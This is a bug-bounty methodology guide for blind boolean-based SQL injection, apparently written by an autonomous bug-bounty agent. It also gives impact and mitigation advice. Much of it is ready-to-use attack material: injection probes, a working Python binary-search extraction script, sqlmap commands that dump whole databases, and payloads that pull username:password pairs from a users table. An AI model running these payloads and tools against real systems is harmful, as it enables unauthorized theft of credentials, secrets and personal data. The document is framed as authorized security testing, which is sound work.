# Blind Boolean-Based SQL Injection Testing

**Category:** Web Application
**Sub-Category (if any):** Blind SQL Injection
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Blind SQL injection testing is permitted; high-volume automated requests may require rate-limit approval.
- Legal note: [Reference to internal rule]^[Rule-7.6]

## 2. Overview
Blind boolean-based SQL injection exploits conditional responses where the application returns distinct outputs (e.g., "Product found" vs. "No results") based on a true/false SQL condition embedded in the query. Unlike union-based injection, no database content is directly rendered — each bit of data must be inferred character by character through binary search. This technique works against all major databases and is especially common in search, filter, and profile-update endpoints where the response differs reliably on boolean conditions. Although slower than union-based attacks, boolean blind is one of the most prevalent SQLi classes because it does not require error messages or visible output columns. Impact is identical to any other SQLi: full data exfiltration, though extraction speed is limited.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| sqlmap | v1.8.0 | `pip install sqlmap` | [Link][^sqlmap-source] |
| Burp Suite Professional | v2024.1 | N/A (commercial) | [Link][^burp-source] |
| Python 3 | v3.11+ | system package manager | [Link][^python-source] |
| jq | v1.7 | `apt install jq` | [Link][^jq-source] |

## 4. Step-by-Step Procedure

### Phase 1 — Detect Boolean Condition
1. Identify a parameter that produces a measurable difference in response on valid vs. invalid conditions.
2. Send baseline requests:
   ```
   GET /search?q=apple        → 200, "Found 5 results"
   GET /search?q=zzzzzzzz     → 200, "Found 0 results"
   ```
3. Inject boolean probes — look for response differences:
   ```
   GET /search?q=apple' AND '1'='1    → 200, "Found 5 results"  (same as baseline)
   GET /search?q=apple' AND '1'='2    → 200, "Found 0 results"  (different)
   ```
   If both return the same output, the parameter may be numeric or the quote is being escaped. Try:
   ```
   GET /search?q=apple AND 1=1        → "Found 5 results"
   GET /search?q=apple AND 1=2        → "Found 0 results"
   ```

### Phase 2 — Content-Length & Timing Analysis
4. Use Burp Comparer to detect subtle response differences:
   - Select two requests (one true, one false) in Burp.
   - Send to Comparer → compare by bytes.
   - Even a single-byte difference (e.g., a different error message line) can confirm injection.
5. When responses are identical byte-for-byte, fall back to time-based (see time-based SQLi methodology). Boolean requires a differential.

### Phase 3 — Binary Search Data Extraction (Manual)
6. Confirm the injection is exploitable by extracting the database version character by character.
   **MySQL example — test first character of version()**:
   ```
   GET /search?q=apple' AND ASCII(SUBSTRING(VERSION(),1,1)) > 77-- -
   ```
   (77 = 'M'). If true → character is > 'M'; narrow down with binary search:
   ```
   GET /search?q=apple' AND ASCII(SUBSTRING(VERSION(),1,1)) > 80-- -   (80 = 'P')
   GET /search?q=apple' AND ASCII(SUBSTRING(VERSION(),1,1)) > 82-- -   (82 = 'R')
   GET /search?q=apple' AND ASCII(SUBSTRING(VERSION(),1,1)) = 56-- -   (56 = '8')  → confirms "8.x.x"
   ```

7. Generic binary search script (Python):
   ```python
   import requests
   url = "https://target.com/search"
   chars = ""
   for pos in range(1, 64):        # extract up to 64 characters
       low, high = 32, 126         # printable ASCII range
       while low <= high:
           mid = (low + high) // 2
           payload = f"apple' AND ASCII(SUBSTRING((SELECT table_name FROM information_schema.tables LIMIT 1 OFFSET 0),{pos},1)) > {mid}-- -"
           r = requests.get(url, params={"q": payload})
           if "Found 5 results" in r.text:
               low = mid + 1
           else:
               high = mid - 1
       ch = chr(low) if 32 <= low <= 126 else '?'
       chars += ch
       print(f"[+] Position {pos}: '{ch}' → so far: {chars}")
       if ch == ' ' or '//' in chars:  # heuristic stop
           break
   print(f"[+] Extracted: {chars}")
   ```

### Phase 4 — Automation with sqlmap
8. Run sqlmap with boolean technique only (minimizes noise):
   ```bash
   sqlmap -u "https://target.com/search?q=apple" --technique=B --batch --dump
   ```
9. Tune for speed (more threads, no time-based delays):
   ```bash
   sqlmap -u "https://target.com/search?q=apple" --technique=B --threads=10 --batch --eta
   ```
10. Use a request file for authenticated or complex sessions:
    ```bash
    sqlmap -r search-auth-request.txt --technique=B --threads=5 --batch --dump-all
    ```
11. Use `--string` or `--not-string` to help sqlmap identify the boolean oracle if it struggles:
    ```bash
    sqlmap -u "https://target.com/search?q=apple" --string="Found 5 results" --technique=B --batch
    ```

### Phase 5 — Blind Extraction of Multiple Records
12. Use `LIMIT`/`OFFSET` to iterate through rows:
    ```
    -- First row, first column
    ' AND ASCII(SUBSTRING((SELECT concat(username,':',password) FROM users LIMIT 1 OFFSET 0),1,1)) > 64--
    -- Second row
    ' AND ASCII(SUBSTRING((SELECT concat(username,':',password) FROM users LIMIT 1 OFFSET 1),1,1)) > 64--
    ```

> **Tip:** Boolean blind is heavily affected by network latency and application response time variability. Use Burp's "Response Comparison" feature or a script that averages 2–3 requests per condition. If response times fluctuate naturally (e.g., >200ms variation), prefer time-based blind or OOB instead. For post-request state changes (e.g., cart additions), ensure the boolean condition does not mutate server state.

## 5. Verification & Validation
- Show a script run that extracts at least 8 contiguous characters of a known value (e.g., `DATABASE()` or `VERSION()`) to prove the oracle works.
- Capture side-by-side HTTP responses showing the difference between true and false conditions.
- For sqlmap output: verify it reports "retrieved: 5 entries" and the data is correct by cross-referencing one known value (e.g., extract first user email).
- Proof must include the boolean condition payload, the true response, and the false response — with content-length or content-body difference highlighted.

## 6. Impact Assessment
- **CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
- **CVSS v3.1:** 9.1 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N) — Same impact as union-based; extraction is just slower.
- **Real-world consequences:** Complete database extraction given sufficient time. In 2024 HackerOne reports, blind boolean SQLi in search endpoints was the #1 vector for critical data leaks. Attackers can extract password hashes, MFA secrets, API keys, and PII at a rate of ~1–10 chars per second depending on network conditions.

## 7. Mitigation & Defense Recommendations
- **Short-term:** WAF rules blocking `AND 1=1`, `OR 1=1`, `ASCII(`, `SUBSTRING(` patterns. Rate-limit search endpoints to slow automated extraction.
- **Long-term:** Parameterized queries eliminate boolean blind entirely. Use an ORM with prepared statements. Return generic error messages — never reveal row count differences in the response body. If possible, ensure SELECT responses are identical in structure regardless of row count (e.g., always return a fixed JSON envelope).

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.6 | Prove impact beyond technically possible — You must extract at minimum one meaningful data element (e.g., database user, version, or a column name) to demonstrate the blind oracle is exploitable in practice. |

## 9. References
[^1]: OWASP — Blind SQL Injection. https://cheatsheetseries.owasp.org/cheatsheets/Blind_SQL_Injection_Cheat_Sheet.html (accessed 2026-07-06).
[^2]: PortSwigger — Blind SQL Injection. https://portswigger.net/web-security/sql-injection/blind (accessed 2026-07-06).
[^3]: sqlmap — Usage and documentation. https://github.com/sqlmapproject/sqlmap/wiki/Usage (accessed 2026-07-06).
[^sqlmap-source]: https://github.com/sqlmapproject/sqlmap (accessed 2026-07-06).
[^burp-source]: https://portswigger.net/burp (accessed 2026-07-06).
[^jq-source]: https://jqlang.github.io/jq/ (accessed 2026-07-06).
[^python-source]: https://www.python.org/ (accessed 2026-07-06).
[^Rule-7.6]: Prove impact — Internal policy requiring demonstrable data extraction in SQLi reports.
